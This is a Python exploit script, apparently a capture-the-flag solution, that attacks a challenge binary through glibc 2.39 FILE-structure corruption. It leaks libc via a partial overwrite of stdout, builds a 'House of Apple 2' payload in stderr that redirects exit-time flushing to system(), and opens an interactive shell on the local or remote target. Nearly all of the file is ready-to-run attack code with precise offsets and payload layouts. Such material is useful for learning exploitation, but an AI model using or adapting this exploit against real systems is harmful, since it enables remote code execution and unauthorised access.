#!/usr/bin/env python3
"""
The Emptiness Machine -- FSOP exploit.

    scanf("%40s",  stdout)   -> writes 40 bytes INSIDE _IO_2_1_stdout_
    scanf("%224s", stderr)   -> writes 224 bytes INSIDE _IO_2_1_stderr_

Stage 1 (leak)
    Send only 32 bytes instead of 40 so scanf's own NUL terminator lands on the
    low byte of _IO_write_base.  setbuf(stdout, NULL) left write_base and
    write_ptr both at &stdout->_shortbuf (stdout+0x83); zeroing the low byte
    drags write_base down to stdout+0x40 while write_ptr stays put, so the next
    printf flushes write(1, stdout+0x40, 0x43).  The first 8 bytes of that dump
    are _IO_buf_end == stdout+0x84 -> deterministic libc leak, no brute force.

    _flags = 0xfbad1800 = _IO_MAGIC | _IO_IS_APPENDING | _IO_CURRENTLY_PUTTING
    _IO_IS_APPENDING matters: without it new_do_write() tries an lseek() that
    fails on a socket and nothing is ever written.

Stage 2 (RCE)
    House of Apple 2.  glibc 2.39 validates the main vtable against
    __libc_IO_vtables, so we point it at the legitimate _IO_wfile_jumps and
    hijack _wide_data->_wide_vtable->__doallocate instead, which is not
    validated and is called with the FILE pointer in rdi.

    All three objects (FILE, fake _IO_wide_data, fake jump table) are overlapped
    onto _IO_2_1_stderr_ itself with _wide_data = stderr - 0x10.

    main returns -> exit -> _IO_cleanup -> _IO_flush_all -> system(stderr)

Usage:
    python3 solver.py <host> <port>     # remote
    python3 solver.py                   # local ./the_emptiness_machine
"""

import sys
import struct
import socket
import subprocess
import time
import select

p64 = lambda x: struct.pack("<Q", x)
p32 = lambda x: struct.pack("<I", x)
u64 = lambda b: struct.unpack("<Q", b.ljust(8, b"\x00"))[0]

# ---- offsets from the libc shipped with the challenge (GLIBC 2.39) ----
STDOUT = 0x2045C0       # _IO_2_1_stdout_
STDERR = 0x2044E0       # _IO_2_1_stderr_
WFILE_JUMPS = 0x202228  # _IO_wfile_jumps
SYSTEM = 0x58750

LOCAL_BIN = "./the_emptiness_machine"
REMOTE = len(sys.argv) > 2
HOST = sys.argv[1] if REMOTE else None
PORT = int(sys.argv[2]) if REMOTE else None
RETRIES = 30


class Tube:
    """Minimal socket / subprocess wrapper so the same code runs both ways."""

    def __init__(self):
        if REMOTE:
            self.s = socket.create_connection((HOST, PORT))
            self.s.settimeout(8)
        else:
            self.p = subprocess.Popen(
                [LOCAL_BIN],
                stdin=subprocess.PIPE,
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
            )
        self.buf = b""

    def _fill(self):
        d = self.s.recv(4096) if REMOTE else self.p.stdout.read(1)
        if not d:
            raise EOFError
        self.buf += d

    def until(self, tok):
        while tok not in self.buf:
            self._fill()
        i = self.buf.index(tok) + len(tok)
        out, self.buf = self.buf[:i], self.buf[i:]
        return out

    def recvn(self, n):
        while len(self.buf) < n:
            self._fill()
        out, self.buf = self.buf[:n], self.buf[n:]
        return out

    def send(self, d):
        if REMOTE:
            self.s.sendall(d)
        else:
            self.p.stdin.write(d)
            self.p.stdin.flush()
        time.sleep(0.05)

    def close(self):
        try:
            self.s.close() if REMOTE else self.p.kill()
        except Exception:
            pass

    def interactive(self):
        sys.stdout.write(self.buf.decode(errors="replace"))
        sys.stdout.flush()
        self.buf = b""
        src = self.s if REMOTE else self.p.stdout
        while True:
            r, _, _ = select.select([src, sys.stdin], [], [])
            if src in r:
                d = self.s.recv(4096) if REMOTE else self.p.stdout.read(1)
                if not d:
                    return
                sys.stdout.write(d.decode(errors="replace"))
                sys.stdout.flush()
            if sys.stdin in r:
                line = sys.stdin.readline()
                if not line:
                    return
                self.send(line.encode())


WHITESPACE = set(b" \t\n\v\f\r")  # %s stops on these; NUL bytes are fine


def build_stderr_payload(libc):
    """224 bytes: FILE + fake _IO_wide_data + fake jump table, all overlapped."""
    stderr_ = libc + STDERR
    wide = stderr_ - 0x10  # fake _IO_wide_data AND fake jump table
    system = libc + SYSTEM
    jumps = libc + WFILE_JUMPS

    # 0x00 _flags -> also the command string passed to system()
    #   'e'  (0x65): bit1 _IO_UNBUFFERED = 0, bit3 _IO_NO_WRITES = 0
    #   0x80       : bit3 _IO_CURRENTLY_PUTTING = 0, bit7 _IO_USER_LOCK = 1
    #                (_IO_USER_LOCK makes _IO_flockfile a no-op, so _lock is
    #                 never dereferenced and can stay NULL)
    #   command is "e\x80;sh" -- the shell errors on the first word, then runs sh.
    #   _IO_read_ptr at 0x08 must be zero, so the string caps at 8 chars and
    #   "/bin/sh" is impossible ('/' = 0x2f has bit 1 set).
    pay = b"e\x80;sh\x00\x00\x00"
    pay += p64(0)        # 0x08 _IO_read_ptr    == wide->_IO_write_base (must be 0)
    pay += p64(0)        # 0x10 _IO_read_end
    pay += p64(0)        # 0x18 _IO_read_base
    pay += p64(0)        # 0x20 _IO_write_base  == wide->_IO_buf_base   (must be 0)
    pay += p64(1)        # 0x28 _IO_write_ptr   > write_base -> _IO_flush_all fires
    pay += p64(0)        # 0x30 _IO_write_end
    pay += p64(0)        # 0x38 _IO_buf_base
    pay += p64(0)        # 0x40 _IO_buf_end
    pay += p64(0)        # 0x48 _IO_save_base
    pay += p64(0)        # 0x50 _IO_backup_base
    pay += p64(system)   # 0x58 _IO_save_end    == fake_jumps->__doallocate (+0x68)
    pay += p64(0)        # 0x60 _markers
    pay += p64(0)        # 0x68 _chain
    pay += p64(0)        # 0x70 _fileno / _flags2
    pay += p64(0)        # 0x78 _old_offset
    pay += p64(0)        # 0x80 _cur_column / _vtable_offset (must be 0) / _shortbuf
    pay += p64(0)        # 0x88 _lock
    pay += p64(0)        # 0x90 _offset
    pay += p64(0)        # 0x98 _codecvt
    pay += p64(wide)     # 0xA0 _wide_data = stderr - 0x10
    pay += p64(0)        # 0xA8 _freeres_list
    pay += p64(0)        # 0xB0 _freeres_buf
    pay += p64(0)        # 0xB8 __pad5
    pay += p64(0)        # 0xC0 _mode = 0
    pay += p64(0)        # 0xC8 _unused2
    pay += p64(wide)     # 0xD0 == wide->_wide_vtable  (wide + 0xE0)
    pay += p64(jumps)    # 0xD8 vtable = _IO_wfile_jumps (passes IO_validate_vtable)
    assert len(pay) == 224
    return pay


def attempt():
    t = Tube()
    t.until(b"Rin's interaction: ")

    # ---- stage 1: leak ----
    # exactly 32 bytes -> scanf's NUL lands on _IO_write_base's low byte
    stage1 = p32(0xFBAD1800) + p32(0) + p64(0) * 3
    assert len(stage1) == 32 and not (set(stage1) & WHITESPACE)
    t.send(stage1 + b"\n")

    dump = t.recvn(0x43)          # write(1, stdout+0x40, 0x43)
    buf_end = u64(dump[0:8])      # _IO_buf_end = &stdout->_shortbuf + 1
    libc = buf_end - 0x84 - STDOUT
    if libc & 0xFFF or (libc >> 40) == 0:
        t.close()
        return None, "bad leak: " + hex(buf_end)

    # ---- stage 2: House of Apple 2 ----
    pay = build_stderr_payload(libc)
    bad = set(pay) & WHITESPACE
    if bad:
        # ASLR put a whitespace byte inside one of the embedded libc pointers,
        # so %224s would truncate there. Reconnect and try again.
        t.close()
        return None, "whitespace byte in payload (%s)" % [hex(b) for b in bad]

    t.until(b"Rin's interaction: ")
    t.send(pay)  # no newline: it would corrupt _wide_data
    return t, libc


def main():
    for i in range(RETRIES):
        t, info = attempt()
        if t:
            print("[+] libc base =", hex(info))
            break
        print("[-] attempt %d: %s" % (i + 1, info))
        time.sleep(0.2)
    else:
        sys.exit("[-] gave up after %d attempts" % RETRIES)

    time.sleep(0.5)
    print("[+] shell -> type commands")
    t.send(b"cat flag* 2>/dev/null; ls -la\n")
    t.interactive()


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        pass